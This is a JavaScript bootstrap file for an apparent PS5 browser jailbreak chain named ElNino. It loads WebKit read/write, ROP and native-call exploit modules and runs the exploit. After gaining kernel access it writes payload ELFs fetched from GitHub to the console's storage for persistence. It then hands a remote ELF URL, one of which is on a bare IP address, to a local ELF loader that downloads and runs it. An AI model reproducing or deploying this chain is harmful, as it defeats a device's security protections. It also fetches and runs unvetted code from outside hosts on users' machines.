//#region Errors
window.onerror = function (message, source, line, column, error) {
  let msg = message;

  if (error && error.stack) {
    msg += `\n${error.stack}`;
  } else {
    msg += `\n@${source}:${line}:${column}`;
  }

  logger.error(msg);
  return true;
};

window.onunhandledrejection = function (event) {
  const err = event.reason;

  let msg = err && err.message ? err.message : String(err);

  if (err && err.stack) {
    msg += `\n${err.stack}`;
  }

  logger.error(msg);
};
//#endregion

//#region Loader
const LOAD_TIMEOUT_MS = 15000;
const CACHE_TAG = String(Date.now());

// Base URL for the rest of the src/ chain. Derived from where main.js itself
// was loaded from, so if index.html fell back to the GitHub Pages copy of
// main.js, its dependencies are pulled from the same origin rather than from
// the (possibly broken) host the page is served on.
const CHAIN_BASE = (function () {
  const self = document.currentScript && document.currentScript.src;
  // Strip the trailing "src/main.js" (and any query string) to get the root
  // that contains the src/ directory.
  const m = self && self.match(/^(.*\/)src\/main\.js(?:\?.*)?$/);
  return m ? m[1] : '';
})();

function load_script(src) {
  if (CHAIN_BASE && src.indexOf('://') === -1) {
    src = CHAIN_BASE + src;
  }
  return new Promise((resolve, reject) => {
    const script = document.createElement('script');
    const timer = setTimeout(() => {
      cleanup();
      reject(new Error(`Timeout loading script: ${src}`));
    }, LOAD_TIMEOUT_MS);

    function cleanup() {
      clearTimeout(timer);
      script.onload = null;
      script.onerror = null;
      script.remove();
    }

    script.src = src.includes('?') ? src : `${src}?v=${CACHE_TAG}`;
    script.onload = () => {
      cleanup();
      resolve();
    };
    script.onerror = () => {
      cleanup();
      reject(new Error(`Failed to load script: ${src}`));
    };

    document.head.appendChild(script);
  });
}
//#endregion

//#region Bootstrap
async function main() {
  await load_script('src/core.js');
  logger.init();

  version.init();

  await load_script('src/firmware/supported.js');

  if (version.console !== 5) throw new Error(`Unsupported console ${version.console}`);

  // Autodetect firmware, show it under the brand, and gate on the supported list.
  const fw_supported =
    typeof SUPPORTED_FIRMWARES !== 'undefined' && SUPPORTED_FIRMWARES.indexOf(FW_VERSION) !== -1;
  show_firmware(FW_VERSION, fw_supported);

  if (!fw_supported) {
    const list =
      typeof SUPPORTED_FIRMWARES !== 'undefined' ? SUPPORTED_FIRMWARES.join(', ') : '(none)';
    logger.info(`Firmware ${FW_VERSION} is not supported by ElNino.`);
    logger.info(`Supported firmwares: ${list}.`);
    set_status('Unsupported firmware');
    return;
  }

  logger.info(`Detected PS5 firmware ${FW_VERSION} — supported.`);

  await load_script(`src/firmware/offsets/${FW_VERSION}.js`);
  if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {
    throw new Error(`Offsets do not match firmware ${FW_VERSION}`);
  }
  if (OFFSETS.calibrated === false) {
    logger.info(`offsets: placeholder values for ${FW_VERSION}`);
  }
  await load_script(`src/firmware/calibration/${FW_VERSION}.js`);
  if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {
    throw new Error(`Calibration does not match firmware ${FW_VERSION}`);
  }
  if (!GEOMETRY.calibrated) {
    logger.info(`geometry: placeholder values for ${FW_VERSION}`);
  }
  await load_script('src/firmware/impl.js');
  await load_script('src/webkit/arw.js');
  const bootScript = /(?:\?|&)(?:full|debug|slow)=1\b/.test(window.location.search)
 ? 'src/native/boot.original.js'
 : 'src/native/boot.fast.js';
 await load_script(bootScript);
  await load_script('src/native/rop.js');
  await load_script('src/native/call.js');
  await load_script('src/native/arena.js');
  await load_script('src/userland.js');
  await load_script('src/webkit/fontranges-entry.js');

  const result = await fontranges_main();

  if (!result.ok) {
    logger.error(`verdict: ${result.verdict}`);
    return;
  }

  show_success();
  logger.info(`pid = ${result.verdict}`);

  // 13.60-style autoload: with kernel R/W live, drop the 14.xx payload set
  // into /data/ps5_autoloader so later tile boots autoload it from /data.
  set_status('Saving autoload payloads');
  try {
    // The chain keeps ticking a few font cycles for ~40 ms after the verdict.
    // A native call fired inside that window kills the WebContent process, so
    // let the carrier go quiet first.
    await new Promise((r) => setTimeout(r, 1500));
    logger.info('autoload: writing /data/ps5_autoloader ...');
    logger.info('autoload: ' + (await autoload14_save()));
  } catch (autoload_err) {
    logger.error('autoload: ' + ((autoload_err && autoload_err.message) || autoload_err));
  }


  // Chain is done and elfldr is up on 127.0.0.1:9021. Auto-load the Payload
  // Manager the same way the working button does: a TOP-LEVEL NAVIGATION to
  // elfldr's ?uri endpoint (NOT XHR -- a navigation to http://127.0.0.1 is not
  // mixed-content-blocked, so this works from https/GitHub too). elfldr
  // downloads + spawns pldmgr itself. We wait a moment so elfldr has bound 9021.
  try {
    // NOTE: must be an UNCOMPRESSED host. GitHub Pages (and many CDNs) gzip
    // this .elf (Content-Encoding: gzip), which elfldr's sceHttp fetch cannot
    // handle -- it mallocs Content-Length (the COMPRESSED size) and reads gzip
    // bytes, so the ELF is corrupt/truncated. raw.githubusercontent.com serves
    // it raw: application/octet-stream, real Content-Length, no gzip, 200 direct
    // (no redirect). Change the owner/repo/branch here if you fork or rename.
    const TILE_URL = 'https://raw.githubusercontent.com/PSH5JB/PSH5/main/elnino/payloads/ps514wkal-v1.0.7.elf';
    // Default: hand the Home-Screen autoloader installer to elfldr, so the
    // console gets the offline tile the way the 13.60 Relapse setup worked
    // (chain -> elfldr -> installer -> AppCache -> /data/elnino_autoloader/autoload.elf).
    // ?pld=1 restores the plain Payload Manager handoff.
    const wantPld = /[?&]pld=1\b/.test(window.location.search || '');
    const pmUrl = wantPld
      ? 'http://167.99.91.255/elnino/payloads/pldmgr_v0.6.6.elf'
      : TILE_URL;
    const dest = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(pmUrl);
    logger.info('');
    logger.info(wantPld
      ? '=== Jailbreak complete - loading PS5 Payload Manager v0.6.6 now ==='
      : '=== Jailbreak complete - installing the PS5 14.xx JB tile now ===');
    logger.info(`via elfldr: ${dest}`);
    setTimeout(() => { try { window.location.href = dest; } catch (e) {} }, 3000);
  } catch (e) {
    logger.error(`pldmgr autoload: ${(e && e.message) || e}`);
  }
}
//#endregion

//#region Firmware UI
// Shows the autodetected firmware under the brand line and colours it by support.
function show_firmware(fw, supported) {
  try {
    const el = document.getElementById('fw-detect');
    if (!el) return;
    el.textContent = `PS5 firmware ${fw} — ${supported ? 'supported' : 'not supported'}`;
    el.classList.remove('fw-ok', 'fw-bad');
    el.classList.add(supported ? 'fw-ok' : 'fw-bad');
    el.hidden = false;
  } catch (ignore) {}
}

// Updates the console status pill (e.g. "Ready" -> "Unsupported firmware").
function set_status(text) {
  try {
    const t = document.getElementById('status-text');
    if (t) t.textContent = text;
  } catch (ignore) {}
}

// Shown once when the chain succeeds: a success banner at the bottom (the green
// twin of the red restart banner) telling the user the jailbreak is done.
function show_success() {
  try {
    if (typeof window.writeLog === 'function') window.writeLog('Jailbreak complete - ElNino chain', 'success');
    const el = document.getElementById('success-banner');
    if (el) {
      el.innerHTML =
        '\uD83C\uDFC4 <strong>Jailbreak complete!</strong> ElNino rode the wave all the way in &mdash; your PS5 is yours now. Go have some fun. \uD83E\uDD19';
      el.hidden = false;
    }
    set_status('Jailbroken');
  } catch (ignore) {}
}
//#endregion


//#region 14.xx autoload (same end state the 13.60 Relapse page kexp.js wrote)
// After the chain lands, fetch the 14.xx payload set and write it to
// /data/ps5_autoloader together with autoload.txt. The unified autoloader that
// ships inside the ElNino tile reads /data/ps5_autoloader/autoload.txt on every
// boot, so later runs need no USB stick and no network for the payloads.
const AUTOLOAD14_DIR = '/data/ps5_autoloader';
const AUTOLOAD14_CHUNK = 0xe000;
const AUTOLOAD14_NAMES = ['kstuff-ng-fastrace.elf', 'nexHEN-PS5.elf', 'shadowmountplus-14.xx.elf'];
const AUTOLOAD14_TXT = [
  'kstuff-ng-fastrace.elf',
  '!5000',
  'nexHEN-PS5.elf',
  '!5000',
  'shadowmountplus-14.xx.elf',
  '',
].join('\n');

function autoload14_xhr(url) {
  try {
    const xhr = new XMLHttpRequest();
    xhr.open('GET', url, false);
    xhr.overrideMimeType('text/plain; charset=x-user-defined');
    xhr.send(null);
    if (xhr.status !== 200) return null;
    const text = xhr.responseText || '';
    if (text.length < 0x1000) return null;
    if (text.charCodeAt(0) !== 0x7f || text.charCodeAt(1) !== 0x45 ||
        text.charCodeAt(2) !== 0x4c || text.charCodeAt(3) !== 0x46) return null;
    const out = new Uint8Array(text.length);
    for (let i = 0; i < text.length; i++) {
      const c = text.charCodeAt(i);
      out[i] = c >= 0xf780 ? (c - 0xf780 + 0x80) : (c & 0xff);
    }
    return out;
  } catch (e) {
    return null;
  }
}

function autoload14_fetch(name) {
  const urls = [
    CHAIN_BASE + 'payloads/' + name,
    'https://raw.githubusercontent.com/PSH5JB/PSH5/main/ps5_autoloader/' + name,
    'https://psh5jb.github.io/PSH5/ps5_autoloader/' + name,
  ];
  for (let i = 0; i < urls.length; i++) {
    const bytes = autoload14_xhr(urls[i]);
    if (bytes) return bytes;
  }
  throw new Error('fetch failed: ' + name);
}

function autoload14_write(path, bytes) {
  return with_arena(() => {
    const name = alloc_string(path);
    const fd = native_syscall(SYSCALL.open, [name, O_CREAT | O_WRONLY | O_TRUNC, 0x1ff]);
    if (fd < 0n) throw new Error('open ' + path + ' (' + to_hex(fd) + ')');
    try {
      let done = 0;
      while (done < bytes.length) {
        const n = Math.min(AUTOLOAD14_CHUNK, bytes.length - done);
        const mark = arena_mark();
        try {
          const buf = malloc(n);
          write_buffer(buf, bytes.subarray(done, done + n));
          const w = native_syscall(SYSCALL.write, [fd, buf, n]);
          if (w <= 0n) throw new Error('write ' + path + ' (' + to_hex(w) + ')');
          done += Number(w);
        } finally {
          arena_release(mark);
        }
      }
      return done;
    } finally {
      native_syscall(SYSCALL.close, [fd]);
    }
  });
}

async function autoload14_save() {
  const mk = with_arena(() => native_syscall(SYSCALL.mkdir, [alloc_string(AUTOLOAD14_DIR), 0x1ff]));
  logger.info('autoload: mkdir ' + AUTOLOAD14_DIR + ' rv=' + to_hex(mk));
  let total = 0;
  for (let i = 0; i < AUTOLOAD14_NAMES.length; i++) {
    const name = AUTOLOAD14_NAMES[i];
    logger.info('autoload: fetch ' + name);
    const bytes = autoload14_fetch(name);
    logger.info('autoload: fetched ' + name + ' ' + bytes.length + ' B');
    const wrote = autoload14_write(AUTOLOAD14_DIR + '/' + name, bytes);
    total += wrote;
    logger.info('autoload: wrote ' + name + ' ' + wrote + ' B');
  }
  write_file(AUTOLOAD14_DIR + '/autoload.txt', AUTOLOAD14_TXT);
  logger.info('autoload: wrote autoload.txt');
  return AUTOLOAD14_NAMES.length + ' payloads, ' + total + ' B -> ' + AUTOLOAD14_DIR;
}
//#endregion

main().catch((error) => logger.error((error && error.stack) || error));
